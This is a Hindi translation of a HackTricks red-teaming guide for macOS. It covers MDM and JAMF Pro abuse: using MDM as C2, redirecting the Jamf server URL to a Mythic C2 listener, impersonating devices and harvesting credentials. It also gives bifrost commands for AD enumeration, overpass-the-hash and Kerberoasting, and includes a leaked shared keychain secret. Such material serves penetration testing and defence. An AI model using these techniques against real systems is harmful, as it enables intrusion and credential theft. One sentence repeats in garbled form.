# <span class="translation-source-anchor" id="macos-red-teaming"></span>macOS रेड टीमिंग

{{#include ../../banners/hacktricks-training.md}}


## <span class="translation-source-anchor" id="abusing-mdms"></span>MDM का दुरुपयोग

- JAMF Pro: `jamf checkJSSConnection`
- Kandji

अगर आप प्रबंधन प्लेटफ़ॉर्म तक पहुँचने के लिए **व्यवस्थापक क्रेडेंशियल से समझौता** करने में सफल हो जाते हैं, तो आप मशीनों में अपना मैलवेयर वितरित करके **संभवतः सभी कंप्यूटरों से समझौता** कर सकते हैं।

MacOS परिवेशों में रेड टीमिंग के लिए यह समझना अत्यधिक अनुशंसित है कि MDM कैसे काम करते हैं:


{{#ref}}
macos-mdm/
{{#endref}}

### <span class="translation-source-anchor" id="using-mdm-as-a-c2"></span>C2 के रूप में MDM का उपयोग

MDM को प्रोफ़ाइलें इंस्टॉल करने, उनकी जाँच करने या हटाने, एप्लिकेशन इंस्टॉल करने, स्थानीय व्यवस्थापक खाते बनाने, फ़र्मवेयर पासवर्ड सेट करने और FileVault कुंजी बदलने की अनुमति होगी...

अपना MDM चलाने के लिए आपको **अपना CSR किसी विक्रेता से हस्ताक्षरित करवाना होगा**, जिसे आप [**https://mdmcert.download/**](https://mdmcert.download/) के ज़रिए हासिल करने की कोशिश कर सकते हैं। और Apple डिवाइस के लिए अपना MDM चलाने हेतु आप [**MicroMDM**](https://github.com/micromdm/micromdm) का उपयोग कर सकते हैं।

MDM में नामांकन करने से प्रबंधन सर्वर का TLS प्रमाणपत्र अपने-आप विश्वसनीय CA **नहीं** बन जाता और न ही ऐप-हस्ताक्षर पहचान मिलती है। अगर सर्वर निजी CA का उपयोग करता है, तो उसके रूट और इंटरमीडिएट प्रमाणपत्र नामांकन प्रोफ़ाइल या किसी अलग ट्रस्ट प्रोफ़ाइल में दिए जाने चाहिए। MDM प्रमाणीकरण के लिए उपयोग की जाने वाली क्लाइंट पहचान एक अलग प्रमाणपत्र होती है।<sup>[[7]](#references)</sup>

डाउनलोड की गई MDM नामांकन प्रोफ़ाइल (`.mobileconfig`) को **System Settings → General → Device Management** में खोलकर स्वीकृत करना आवश्यक है। इसे रूट के रूप में इंस्टॉल किए गए `.pkg` या Safari में खोली गई ZIP फ़ाइल में बस रख देने से मौजूदा Mac का नामांकन चुपचाप नहीं हो जाता। देखें [कॉन्फ़िगरेशन प्रोफ़ाइल का व्यवहार](../macos-auto-start-locations.md#configuration-profiles-mobileconfig)।<sup>[[8]](#references)</sup>

Setup Assistant के दौरान Automated Device Enrollment एक अलग प्रक्रिया है। इसकी अलग-अलग पूर्वापेक्षाओं के लिए देखें [किसी अन्य संगठन के डिवाइस का दुष्ट नामांकन](macos-mdm/enrolling-devices-in-other-organisations.md)।<sup>[[9]](#references)</sup>

**Mythic एजेंट Orthrus** इस तकनीक का उपयोग करता है।

### <span class="translation-source-anchor" id="deploying-a-package-through-a-controlled-mdm"></span>नियंत्रित MDM के ज़रिए पैकेज तैनात करना

**macOS 26 या उसके बाद के संस्करण पर चलने वाले सुपरवाइज़्ड Mac** पर, MDM सेवा का नियंत्रण सिस्टम स्कोप में `com.apple.configuration.package` डिक्लेरेशन की अनुमति देता है।<sup>[[10]](#references)</sup> पैकेज पर ऐसा हस्ताक्षर होना चाहिए जिसे डिवाइस सत्यापित कर सके, लेकिन इसके ऐप को अलग Developer ID हस्ताक्षर की आवश्यकता नहीं होती: Gatekeeper डिवाइस प्रबंधन के माध्यम से इंस्टॉल किए गए ऐप्स की जाँच नहीं करता।<sup>[[11]](#references)</sup> केवल विश्वसनीय सर्वर TLS प्रमाणपत्र से ऑपरेटर को वह निजी कुंजी या हस्ताक्षर करने का अधिकार नहीं मिलता जिसकी उस पैकेज हस्ताक्षर के लिए आवश्यकता है। ऑपरेटर को उस पैकेज हस्ताक्षर के लिए आवश्यक निजी कुंजी या हस्ताक्षर करने का अधिकार।<sup>[[11]](#references)[[12]](#references)</sup>

एक हस्ताक्षरित परीक्षण पैकेज बनाएँ, उसका डाइजेस्ट निकालें और पैकेज तथा `ManifestURL` plist—दोनों को HTTPS पर प्रकाशित करें। मैनिफ़ेस्ट में एक `software-package` एसेट होना चाहिए, जिसमें उसका URL और SHA-256 हो, साथ ही एक विशिष्ट `bundle-identifier` और `bundle-version` भी हो।<sup>[[11]](#references)</sup> फिर उस मैनिफ़ेस्ट URL के साथ पैकेज डिक्लेरेशन भेजें और `InstallBehavior.Install` को `Required` पर सेट करें; इंस्टॉलेशन या त्रुटियों की जाँच के लिए `package.list` स्टेटस आइटम देखें।<sup>[[10]](#references)[[11]](#references)</sup>

```bash
pkgbuild --component ./Test.app --install-location /Applications --sign "Package Signing Certificate" ./Test.pkg
shasum -a 256 ./Test.pkg
```

MDM सेवा के माध्यम से सबमिट की गई न्यूनतम आवश्यक इंस्टॉल घोषणा कुछ इस तरह दिखती है (URL और दोनों UUID बदलें)।<sup>[[10]](#references)</sup>

```json
{
  "Type": "com.apple.configuration.package",
  "Identifier": "11111111-1111-4111-8111-111111111111",
  "ServerToken": "22222222-2222-4222-8222-222222222222",
  "Payload": {
    "ManifestURL": "https://mdm.example.org/TestPackage.plist",
    "InstallBehavior": {"Install": "Required"}
  }
}
```

### <span class="translation-source-anchor" id="abusing-jamf-pro"></span>JAMF PRO का दुरुपयोग

JAMF **कस्टम स्क्रिप्ट** (सिस्टम एडमिन द्वारा विकसित स्क्रिप्ट), **नेटिव पेलोड** (स्थानीय खाते बनाना, EFI पासवर्ड सेट करना, फ़ाइल/प्रोसेस की निगरानी...) और **MDM** (डिवाइस कॉन्फ़िगरेशन, डिवाइस प्रमाणपत्र...) चला सकता है।<sup>[[5]](#references)</sup>

#### <span class="translation-source-anchor" id="jamf-self-enrolment"></span>JAMF स्व-पंजीकरण

यह देखने के लिए `https://<company-name>.jamfcloud.com/enroll/` जैसे किसी पेज पर जाएँ कि क्या उनके यहाँ **स्व-पंजीकरण सक्षम** है। अगर यह सक्षम है, तो यह **पहुँच के लिए क्रेडेंशियल माँग सकता है**।

पासवर्ड स्प्रेइंग हमला करने के लिए आप [**JamfSniper.py**](https://github.com/WithSecureLabs/Jamf-Attack-Toolkit/blob/master/JamfSniper.py) स्क्रिप्ट का उपयोग कर सकते हैं।

इसके अलावा, सही क्रेडेंशियल मिल जाने के बाद आप अगले फ़ॉर्म से अन्य उपयोगकर्ता नामों पर ब्रूट-फ़ोर्स हमला कर सकते हैं:

![JAMF PRO का दुरुपयोग - JAMF स्व-पंजीकरण: इसके अलावा, सही क्रेडेंशियल मिल जाने के बाद आप अगले फ़ॉर्म से अन्य उपयोगकर्ता नामों पर ब्रूट-फ़ोर्स हमला कर सकते हैं](<../../images/image (107).png>)

#### <span class="translation-source-anchor" id="jamf-device-authentication"></span>JAMF डिवाइस प्रमाणीकरण

<figure><img src="../../images/image (167).png" alt=""><figcaption></figcaption></figure>

**`jamf`** बाइनरी में कीचेन खोलने का सीक्रेट मौजूद था, जो खोज के समय **सभी के बीच साझा** किया गया था। वह था: **`jk23ucnq91jfu9aj`**।<sup>[[5]](#references)</sup>\
इसके अलावा, jamf **स्थायी रूप से मौजूद रहता है** एक **LaunchDaemon** के रूप में **`/Library/LaunchAgents/com.jamf.management.agent.plist`**

#### <span class="translation-source-anchor" id="jamf-device-takeover"></span>JAMF डिवाइस टेकओवर

**JSS** (Jamf Software Server) का **URL** , जिसका उपयोग **`jamf`** करेगा, यहाँ स्थित है **`/Library/Preferences/com.jamfsoftware.jamf.plist`**।\
इस फ़ाइल में मूलतः URL होता है:

```bash
plutil -convert xml1 -o - /Library/Preferences/com.jamfsoftware.jamf.plist

[...]
	<key>is_virtual_machine</key>
	<false/>
	<key>jss_url</key>
	<string>https://subdomain-company.jamfcloud.com/</string>
	<key>last_management_framework_change_id</key>
	<integer>4</integer>
[...]
```

इसलिए, कोई हमलावर एक दुर्भावनापूर्ण पैकेज (`pkg`) रख सकता है, जो इंस्टॉल होने पर **इस फ़ाइल को ओवरराइट** करे और **URL को Typhon एजेंट के Mythic C2 लिसनर पर सेट** करे, ताकि JAMF का C2 के रूप में दुरुपयोग किया जा सके।

```bash
# After changing the URL you could wait for it to be reloaded or execute:
sudo jamf policy -id 0

# TODO: There is an ID, maybe it's possible to have the real jamf connection and another one to the C2
```

#### <span class="translation-source-anchor" id="jamf-impersonation"></span>JAMF प्रतिरूपण

डिवाइस और JMF के बीच **संचार का प्रतिरूपण** करने के लिए आपको चाहिए:

- डिवाइस का **UUID** : `ioreg -d2 -c IOPlatformExpertDevice | awk -F" '/IOPlatformUUID/{print $(NF-1)}'`
- इस स्थान से **JAMF कीचेन** : `/Library/Application\ Support/Jamf/JAMF.keychain`, जिसमें डिवाइस प्रमाणपत्र होता है

इस जानकारी से, **एक VM बनाएँ** , जिसमें **चुराया हुआ** हार्डवेयर **UUID** हो और **SIP अक्षम** हो, **JAMF कीचेन,** Jamf **एजेंट** पर **हुक** लगाएँ और उसकी जानकारी चुरा लें।

#### <span class="translation-source-anchor" id="secrets-stealing"></span>सीक्रेट चुराना

<figure><img src="../../images/image (1025).png" alt=""><figcaption><p>एक</p></figcaption></figure>

आप `/Library/Application Support/Jamf/tmp/` स्थान पर उन **कस्टम स्क्रिप्ट** के लिए भी निगरानी रख सकते हैं, जिन्हें एडमिन Jamf के ज़रिए चलाना चाहें, क्योंकि उन्हें यहाँ **रखा जाता है, चलाया जाता है और फिर हटा दिया जाता है**। इन स्क्रिप्ट में **क्रेडेंशियल हो सकते हैं**।

हालाँकि, **क्रेडेंशियल** इन स्क्रिप्टों को **पैरामीटर** के रूप में दिए जा सकते हैं, इसलिए आपको `ps aux | grep -i jamf` पर नज़र रखनी होगी (बिना रूट यूज़र हुए भी)।

[**JamfExplorer.py**](https://github.com/WithSecureLabs/Jamf-Attack-Toolkit/blob/master/JamfExplorer.py) स्क्रिप्ट नई फ़ाइलें जोड़े जाने और नई प्रक्रिया आर्ग्युमेंट्स की निगरानी कर सकती है।

### <span class="translation-source-anchor" id="macos-remote-access"></span>macOS रिमोट ऐक्सेस

और **MacOS** के "विशेष" **नेटवर्क** **प्रोटोकॉल** के बारे में भी:


{{#ref}}
../macos-security-and-privilege-escalation/macos-protocols.md
{{#endref}}

## <span class="translation-source-anchor" id="active-directory"></span>एक्टिव डायरेक्टरी

कुछ मामलों में आपको **MacOS कंप्यूटर किसी AD से जुड़ा हुआ** मिलेगा। इस स्थिति में, आपको Active Directory को वैसे ही **एन्यूमरेट** करने की कोशिश करनी चाहिए जैसे आप इसके आदी हैं। निम्नलिखित पृष्ठों पर कुछ **मदद** पाएँ:


{{#ref}}
../../network-services-pentesting/pentesting-ldap.md
{{#endref}}


{{#ref}}
../../windows-hardening/active-directory-methodology/
{{#endref}}


{{#ref}}
../../network-services-pentesting/pentesting-kerberos-88/
{{#endref}}

कुछ **स्थानीय MacOS टूल** जो आपकी मदद कर सकता है, वह है `dscl`:

```bash
dscl "/Active Directory/[Domain]/All Domains" ls /
```

इसके अलावा, MacOS के लिए AD की स्वचालित गणना करने और Kerberos के साथ प्रयोग करने हेतु कुछ टूल भी तैयार किए गए हैं:

- [**Machound**](https://github.com/XMCyber/MacHound): MacHound, Bloodhound ऑडिटिंग टूल का एक एक्सटेंशन है, जो MacOS होस्ट पर Active Directory संबंधों को इकट्ठा करने और उनमें डेटा डालने की सुविधा देता है।<sup>[[2]](#references)</sup>
- [**Bifrost**](https://github.com/its-a-feature/bifrost): Bifrost एक Objective-C प्रोजेक्ट है, जिसे macOS पर Heimdal krb5 API के साथ काम करने के लिए बनाया गया है। इस प्रोजेक्ट का लक्ष्य macOS डिवाइसों पर Kerberos की सुरक्षा जाँच को बेहतर बनाना है, इसके लिए मूल API का उपयोग किया जाता है और लक्ष्य पर किसी अन्य फ़्रेमवर्क या पैकेज की आवश्यकता नहीं होती।
- [**Orchard**](https://github.com/its-a-feature/Orchard): Active Directory की गणना करने वाला JavaScript for Automation (JXA) टूल।

### <span class="translation-source-anchor" id="domain-information"></span>डोमेन की जानकारी

```bash
echo show com.apple.opendirectoryd.ActiveDirectory | scutil
```

### <span class="translation-source-anchor" id="users"></span>उपयोगकर्ता

MacOS उपयोगकर्ताओं के तीन प्रकार हैं:

- **स्थानीय उपयोगकर्ता** — स्थानीय OpenDirectory सेवा द्वारा प्रबंधित; वे किसी भी तरह से Active Directory से जुड़े नहीं होते।
- **नेटवर्क उपयोगकर्ता** — अस्थायी Active Directory उपयोगकर्ता, जिन्हें प्रमाणीकरण के लिए DC सर्वर से कनेक्शन की आवश्यकता होती है।
- **मोबाइल उपयोगकर्ता** — Active Directory उपयोगकर्ता, जिनके क्रेडेंशियल और फ़ाइलों का स्थानीय बैकअप होता है।

उपयोगकर्ताओं और समूहों की स्थानीय जानकारी _/var/db/dslocal/nodes/Default._ फ़ोल्डर में संग्रहित होती है।\
उदाहरण के लिए, _mark_ नाम के उपयोगकर्ता की जानकारी _/var/db/dslocal/nodes/Default/users/mark.plist_ में और _admin_ समूह की जानकारी _/var/db/dslocal/nodes/Default/groups/admin.plist_ में संग्रहित होती है।

HasSession और AdminTo एज के अलावा, **MacHound, Bloodhound डेटाबेस में तीन नए एज जोड़ता है** :<sup>[[2]](#references)</sup>

- **CanSSH** - होस्ट पर SSH करने की अनुमति वाली इकाई
- **CanVNC** - होस्ट पर VNC करने की अनुमति वाली इकाई
- **CanAE** - होस्ट पर AppleEvent स्क्रिप्ट निष्पादित करने की अनुमति वाली इकाई

```bash
#User enumeration
dscl . ls /Users
dscl . read /Users/[username]
dscl "/Active Directory/TEST/All Domains" ls /Users
dscl "/Active Directory/TEST/All Domains" read /Users/[username]
dscacheutil -q user

#Computer enumeration
dscl "/Active Directory/TEST/All Domains" ls /Computers
dscl "/Active Directory/TEST/All Domains" read "/Computers/[compname]$"

#Group enumeration
dscl . ls /Groups
dscl . read "/Groups/[groupname]"
dscl "/Active Directory/TEST/All Domains" ls /Groups
dscl "/Active Directory/TEST/All Domains" read "/Groups/[groupname]"

#Domain Information
dsconfigad -show
```

और जानकारी [https://its-a-feature.github.io/posts/2018/01/Active-Directory-Discovery-with-a-Mac/](https://its-a-feature.github.io/posts/2018/01/Active-Directory-Discovery-with-a-Mac/)<sup>[[3]](#references)[[6]](#references)</sup>में

### <span class="translation-source-anchor" id="computer-password"></span>Computer$ पासवर्ड

पासवर्ड प्राप्त करने के लिए:

```bash
bifrost --action askhash --username [name] --password [password] --domain [domain]
```

System कीचेन में **`Computer$`** पासवर्ड तक पहुँचना संभव है।

### <span class="translation-source-anchor" id="over-pass-the-hash"></span>ओवरपास-द-हैश

किसी विशिष्ट उपयोगकर्ता और सेवा के लिए TGT प्राप्त करें:

```bash
bifrost --action asktgt --username [user] --domain [domain.com] \
       --hash [hash] --enctype [enctype] --keytab [/path/to/keytab]
```

TGT प्राप्त हो जाने के बाद, इसे वर्तमान सत्र में इस तरह इंजेक्ट करना संभव है:

```bash
bifrost --action asktgt --username test_lab_admin \
       --hash CF59D3256B62EE655F6430B0F80701EE05A0885B8B52E9C2480154AFA62E78 \
       --enctype aes256 --domain test.lab.local
```

### Kerberoasting

```bash
bifrost --action asktgs --spn [service] --domain [domain.com] \
       --username [user] --hash [hash] --enctype [enctype]
```

प्राप्त सर्विस टिकटों के साथ, दूसरे कंप्यूटरों पर शेयरों तक पहुँचने का प्रयास करना संभव है:

```bash
smbutil view //computer.fqdn
mount -t smbfs //server/folder /local/mount/point
```

## <span class="translation-source-anchor" id="accessing-the-keychain"></span>कीचेन तक पहुँचना

कीचेन में बहुत संभव है कि संवेदनशील जानकारी हो, जिसे कोई प्रॉम्प्ट दिखाए बिना एक्सेस करने पर रेड टीम अभ्यास को आगे बढ़ाने में मदद मिल सकती है:


{{#ref}}
macos-keychain.md
{{#endref}}

## <span class="translation-source-anchor" id="external-services"></span>बाहरी सेवाएँ

MacOS रेड टीमिंग, नियमित Windows रेड टीमिंग से अलग है, क्योंकि आम तौर पर **MacOS कई बाहरी प्लेटफ़ॉर्म के साथ सीधे एकीकृत होता है**। MacOS का एक सामान्य कॉन्फ़िगरेशन है कि कंप्यूटर में **OneLogin के सिंक्रनाइज़ किए गए क्रेडेंशियल से लॉगिन किया जाए और OneLogin के ज़रिए कई बाहरी सेवाओं** (जैसे github, aws...) तक पहुँचा जाए।

## <span class="translation-source-anchor" id="misc-red-team-techniques"></span>रेड टीमिंग की विविध तकनीकें

### <span class="translation-source-anchor" id="safari"></span>सफारी

Safari में फ़ाइल डाउनलोड करने पर, अगर वह “सुरक्षित” फ़ाइल है, तो वह **अपने आप खुल** जाएगी। उदाहरण के लिए, अगर आप **zip डाउनलोड** करते हैं, तो वह अपने आप डीकंप्रेस हो जाएगी:<sup>[[1]](#references)</sup>

<figure><img src="../../images/image (226).png" alt=""><figcaption></figcaption></figure>



## <span class="translation-source-anchor" id="references"></span>संदर्भ

- [1] [Gone Apple Pickin': 2021 में MacOS परिवेशों की रेड टीमिंग - Cedric Owens (DEF CON 29)](https://www.youtube.com/watch?v=IiMladUbL6E)
- [2] [MacHound का परिचय: macOS Active Directory-आधारित हमलों का एक समाधान](https://medium.com/xm-cyber/introducing-machound-a-solution-to-macos-active-directory-based-attacks-2a425f0a22b6)
- [3] [its-a-feature - डोमेन एन्यूमरेशन कमांड (dscl / net / ldapsearch के समकक्ष)](https://gist.github.com/its-a-feature/1a34f597fb30985a2742bb16116e74e0)
- [4] [डार्क साइड में आइए, हमारे पास Apple हैं: macOS प्रबंधन को दुर्भावनापूर्ण बनाना](https://www.youtube.com/watch?v=pOQOh07eMxY)
- [5] [OBTS v3.0: “Jamf कॉन्फ़िगरेशन पर एक हमलावर का नज़रिया” - Luke Roberts / Calum Hall](https://www.youtube.com/watch?v=ju1IYWUv4ZA)
- [6] [Mac के साथ Active Directory की खोज - its-a-feature](https://its-a-feature.github.io/posts/2018/01/Active-Directory-Discovery-with-a-Mac/)
- [7] [Apple — डिवाइस प्रबंधन सेवाओं और डिवाइस के लिए प्रमाणपत्रों का प्रबंधन](https://developer.apple.com/documentation/devicemanagement/managing-certificates-for-device-management-services-and-devices)
- [8] [Apple — Mac पर कॉन्फ़िगरेशन प्रोफ़ाइलों का उपयोग करना](https://support.apple.com/en-gb/guide/mac-help/mh35561/mac)
- [9] [Apple — डिवाइस प्रबंधन नामांकन प्रोफ़ाइलें डिप्लॉय करना](https://developer.apple.com/documentation/devicemanagement/deploying-device-management-enrollment-profiles)
- [10] [Apple — पैकेज की घोषणा](https://developer.apple.com/documentation/devicemanagement/package)
- [11] [Apple — पैकेज इंस्टॉल करना](https://developer.apple.com/documentation/devicemanagement/installing-packages)
- [12] [Apple — पहचानें](https://developer.apple.com/documentation/security/identities)
{{#include ../../banners/hacktricks-training.md}}
